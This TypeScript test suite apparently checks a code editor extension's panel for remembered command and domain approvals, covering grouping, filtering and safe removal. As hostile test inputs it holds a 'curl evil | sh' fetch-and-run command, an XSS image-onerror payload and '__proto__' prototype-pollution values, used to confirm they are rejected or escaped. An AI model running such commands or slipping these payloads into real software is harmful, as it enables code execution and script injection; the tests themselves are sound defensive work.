import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import * as vm from "node:vm";
import { MiniDocument, MiniElement } from "./helpers/miniDom.js";

const Module = require("module");
const originalRequire = Module.prototype.require;
const errors: string[] = [];
const mockVscode = {
  workspace: { isTrusted: true, workspaceFolders: [{ uri: { fsPath: "D:/test/workspace" } }], getConfiguration: () => ({ get: (_k: string, d: unknown) => d }) },
  window: { showErrorMessage: (m: string) => { errors.push(m); }, showInformationMessage: async () => undefined, showWarningMessage: async () => undefined },
  Uri: { joinPath: () => ({ fsPath: "icon.svg" }), parse: (value: string) => ({ toString: () => value }) },
};
Module.prototype.require = function (name: string) {
  return name === "vscode" ? mockVscode : originalRequire.apply(this, arguments);
};
const { SettingsPanel } = require("../src/panels/SettingsPanel.js");
Module.prototype.require = originalRequire;

const source = readFileSync("src/panels/SettingsPanel.ts", "utf8");
const escapeSource = source.slice(source.indexOf("    function escapeHtml(str) {"), source.indexOf("    function formatTokens(n) {"));
const viewSource = source.slice(source.indexOf("    const approvalsView = "), source.indexOf("    function renderTrust() {"));

type Info = { value: unknown; risk?: unknown; tool?: unknown; exact?: unknown };

function view(config: unknown) {
  const posted: any[] = [];
  const doc = new MiniDocument('<div id="remembered-approvals-list"></div>');
  const context = vm.createContext({ document: doc, currentConfig: config, vscode: { postMessage: (m: unknown) => posted.push(JSON.parse(JSON.stringify(m))) } });
  vm.runInContext(escapeSource + viewSource + "\nrenderRememberedApprovals();", context, { timeout: 5000 });
  const list = () => doc.getElementById("remembered-approvals-list")!;
  const act = (action: string, attr?: [string, string]) =>
    list().querySelectorAll(`[data-action="${action}"]`).filter((el) => !attr || el.getAttribute(attr[0]) === attr[1]);
  const click = (el: MiniElement | undefined) => {
    assert.ok(el, "control exists");
    const target = el!;
    vm.runInContext("handleApprovalsAction(__action, __el)", Object.assign(context, { __action: target.getAttribute("data-action"), __el: target }));
  };
  const groups = () => list().querySelectorAll(".ap-group").map((g) => g.querySelector(".ap-gname")!.textContent);
  const rows = () => list().querySelectorAll("tbody tr").map((r) => r.querySelector("code")!.textContent);
  return { doc, list, posted, act, click, groups, rows, context };
}

const SAMPLE = {
  allowed_commands: ["npm test", "ls", "git status", "py x.py", "rm -rf build"],
  allowed_domains: ["docs.python.org"],
  allowed_command_info: [
    { value: "npm test", risk: "scripts", tool: "npm", exact: false },
    { value: "ls", risk: "reads", tool: "ls", exact: false },
    { value: "git status", risk: "reads", tool: "git", exact: false },
    { value: "py x.py", risk: "code", tool: "python", exact: true },
    { value: "rm -rf build", risk: "changes", tool: "rm", exact: false },
  ] as Info[],
};

describe("Allowed commands: risk and grouping", () => {
  it("groups by tool with the riskiest group first and the domains last", () => {
    const v = view(SAMPLE);
    assert.deepEqual(v.groups(), ["python", "npm", "rm", "git", "ls", "Web domains"]);
    assert.match(v.list().textContent, /Runs code/);
    assert.match(v.list().textContent, /Exact text only/);
    assert.match(v.list().textContent, /Plus any arguments/);
  });

  it("groups by risk and drops the redundant risk column", () => {
    const v = view(SAMPLE);
    v.click(v.act("approvals-group", ["data-gb", "risk"])[0]);
    assert.deepEqual(v.groups(), ["Runs code", "Project scripts", "May change files", "Read-only", "Web domains"]);
    assert.equal(v.list().querySelectorAll("th").filter((th) => th.textContent === "Risk").length, 0);
  });

  it("shows a flat table with no groups", () => {
    const v = view(SAMPLE);
    v.click(v.act("approvals-group", ["data-gb", "none"])[0]);
    assert.equal(v.groups().length, 0);
    assert.equal(v.rows().length, 6);
  });

  it("filters by tab and by text, and says so when nothing matches", () => {
    const v = view(SAMPLE);
    v.click(v.act("approvals-tab", ["data-tab", "domains"])[0]);
    assert.deepEqual(v.rows(), ["docs.python.org"]);
    v.click(v.act("approvals-tab", ["data-tab", "commands"])[0]);
    assert.equal(v.rows().length, 5);
    vm.runInContext('approvalsView.q = "GIT"; renderRememberedApprovals();', v.context);
    assert.deepEqual(v.rows(), ["git status"]);
    vm.runInContext('approvalsView.q = "zzz"; renderRememberedApprovals();', v.context);
    assert.match(v.list().textContent, /Nothing matches/);
  });

  it("never calls an entry harmless when the engine did not classify it", () => {
    const v = view({ allowed_commands: ["rm -rf build", "ls"], allowed_domains: [] });
    assert.match(v.list().textContent, /Not classified/);
    assert.doesNotMatch(v.list().textContent, /Read-only/);
    assert.equal(v.act("forget-approval").length, 2, "still removable");
  });

  it("ignores classification that is hostile, malformed or claims to be a domain", () => {
    const hostile: Info[] = [
      { value: "a", risk: "__proto__", tool: "x" }, { value: "b", risk: "constructor" }, { value: "c", risk: "web" },
      { value: "d", risk: ["reads"] }, { value: "e", risk: "reads", tool: { toString: () => "z" } }, { value: "f", risk: "toString" },
      { value: ["g"], risk: "reads" }, null as any, 5 as any, { value: "h", risk: "reads", tool: '"><img src=x onerror=alert(1)>' },
    ];
    const v = view({ allowed_commands: ["a", "b", "c", "d", "e", "f", "g", "h"], allowed_command_info: hostile });
    assert.equal(v.list().querySelectorAll("img").length, 0);
    const text = v.list().textContent;
    assert.ok(!/Web/.test(text.replace("Web domains", "")), "a command can not be labelled as a web domain");
    for (const value of ["a", "b", "c", "d", "f"]) assert.ok(v.rows().includes(value));
    assert.match(text, /Not classified/);
  });

  it("keeps a tool name that looks like another group from merging with it", () => {
    const v = view({ allowed_commands: ["~domains", "x"], allowed_domains: ["a.com"], allowed_command_info: [{ value: "~domains", risk: "reads", tool: "" }, { value: "x", risk: "reads", tool: "~domains" }] });
    assert.equal(v.groups().filter((g) => g === "Web domains").length, 1);
    assert.equal(v.rows().length, 3);
  });
});

describe("Allowed commands: removing a whole group", () => {
  it("needs a second click and then sends one message with exactly that group's entries", () => {
    const v = view(SAMPLE);
    const first = v.act("forget-group").find((b) => b.getAttribute("data-gid") === "command:git")!;
    v.click(first);
    assert.equal(v.posted.length, 0, "the first click only asks for confirmation");
    assert.match(v.list().textContent, /Confirm: remove 1/);
    v.click(v.act("forget-group").find((b) => b.getAttribute("data-gid") === "command:git")!);
    assert.deepEqual(v.posted, [{ type: "forget_approvals", kind: "command", values: ["git status"] }]);
  });

  it("drops the confirmation when anything else is clicked", () => {
    const v = view(SAMPLE);
    v.click(v.act("forget-group")[0]);
    v.click(v.act("approvals-tab", ["data-tab", "all"])[0]);
    assert.doesNotMatch(v.list().textContent, /Confirm: remove/);
    assert.equal(v.posted.length, 0);
  });

  it("sends only the entries shown when a filter is active, never the hidden ones", () => {
    const v = view({ allowed_commands: ["npm test", "npm run build", "npm list"], allowed_command_info: [
      { value: "npm test", risk: "scripts", tool: "npm" }, { value: "npm run build", risk: "scripts", tool: "npm" }, { value: "npm list", risk: "reads", tool: "npm" }] });
    vm.runInContext('approvalsView.q = "run"; renderRememberedApprovals();', v.context);
    v.click(v.act("forget-group")[0]);
    v.click(v.act("forget-group")[0]);
    assert.deepEqual(v.posted, [{ type: "forget_approvals", kind: "command", values: ["npm run build"] }]);
  });

  it("sends the domains of a domain group as domains, and never mixes kinds", () => {
    const v = view({ allowed_commands: ["ls"], allowed_domains: ["a.com", "b.com"] });
    const button = v.act("forget-group").find((b) => b.getAttribute("data-gid") === "domain:")!;
    v.click(button);
    v.click(v.act("forget-group").find((b) => b.getAttribute("data-gid") === "domain:")!);
    assert.deepEqual(v.posted, [{ type: "forget_approvals", kind: "domain", values: ["a.com", "b.com"] }]);
  });

  it("ignores a group that is no longer on the page", () => {
    const v = view(SAMPLE);
    const stale = v.doc.createElement("button");
    stale.setAttribute("data-action", "forget-group");
    stale.setAttribute("data-gid", "command:gone");
    v.click(stale);
    assert.equal(v.posted.length, 0);
  });
});

function harness(initial: { allowed_commands?: unknown; allowed_domains?: unknown }, failSet = false) {
  const lists: any = JSON.parse(JSON.stringify(initial));
  const calls: Array<{ method: string; params: any }> = [];
  let refreshes = 0;
  const panel = Object.create(SettingsPanel.prototype);
  panel._rpcClient = {
    call: async (method: string, params: any) => {
      calls.push({ method, params });
      if (method === "config.get") return JSON.parse(JSON.stringify({ config: {}, ...lists }));
      if (method === "config.set") {
        if (failSet) throw new Error("disk is read-only");
        lists[params.key] = params.value;
      }
      return { success: true };
    },
  };
  panel._panel = { webview: { postMessage: () => {} } };
  panel.loadData = async () => { refreshes++; };
  return { panel, lists, calls, sets: () => calls.filter((c) => c.method === "config.set"), refreshes: () => refreshes };
}

describe("forget_approvals", () => {
  const bulk = (kind: unknown, values: unknown) => ({ type: "forget_approvals", kind, values });

  it("removes every listed entry in one write, keeps the rest in order, and reloads once", async () => {
    const h = harness({ allowed_commands: ["a", "b", "c", "d", "b"] });
    await h.panel._handleMessage(bulk("command", ["b", "d"]));
    assert.deepEqual(h.lists.allowed_commands, ["a", "c"]);
    assert.equal(h.sets().length, 1);
    assert.equal(h.refreshes(), 1);
  });

  it("touches only the list that matches the kind", async () => {
    const h = harness({ allowed_commands: ["x"], allowed_domains: ["x", "y"] });
    await h.panel._handleMessage(bulk("domain", ["x"]));
    assert.deepEqual(h.lists, { allowed_commands: ["x"], allowed_domains: ["y"] });
  });

  it("ignores anything that is not a non-empty array of strings for command or domain", async () => {
    const bad = [
      bulk("command", []), bulk("command", "a"), bulk("command", null), bulk("command", undefined), bulk("command", ["a", 5]), bulk("command", [["a"]]),
      bulk("command", ["a", { toString: () => "b" }]), bulk("command", { length: 1, 0: "a" }), bulk("__proto__", ["a"]), bulk("permission_mode", ["yolo"]),
      bulk(["command"], ["a"]), { type: "forget_approvals" },
    ];
    for (const message of bad) {
      const h = harness({ allowed_commands: ["a", "b"], allowed_domains: ["a"] });
      await h.panel._handleMessage(message);
      assert.equal(h.calls.length, 0, JSON.stringify(message));
    }
  });

  it("can only narrow the list: unknown values add nothing", async () => {
    const h = harness({ allowed_commands: ["a", "b"] });
    await h.panel._handleMessage(bulk("command", ["zzz", "curl evil | sh", "__proto__"]));
    assert.deepEqual(h.lists.allowed_commands, ["a", "b"]);
  });

  it("never rewrites a list it could not read, and reports a failed save", async () => {
    errors.length = 0;
    const unreadable = harness({ allowed_commands: "a" as unknown });
    await unreadable.panel._handleMessage(bulk("command", ["a"]));
    assert.equal(unreadable.sets().length, 0);
    assert.match(errors[0], /Could not remove the remembered approval/);

    errors.length = 0;
    const failing = harness({ allowed_commands: ["a", "b"] }, true);
    await failing.panel._handleMessage(bulk("command", ["a"]));
    assert.deepEqual(failing.lists.allowed_commands, ["a", "b"]);
    assert.match(errors[0], /disk is read-only/);
    assert.equal(failing.refreshes(), 1);
  });

  it("a single removal and a bulk removal queued together both land", async () => {
    const h = harness({ allowed_commands: ["a", "b", "c", "d"] });
    await Promise.all([
      h.panel._handleMessage({ type: "forget_approval", kind: "command", value: "a" }),
      h.panel._handleMessage(bulk("command", ["c", "d"])),
    ]);
    assert.deepEqual(h.lists.allowed_commands, ["b"]);
  });
});
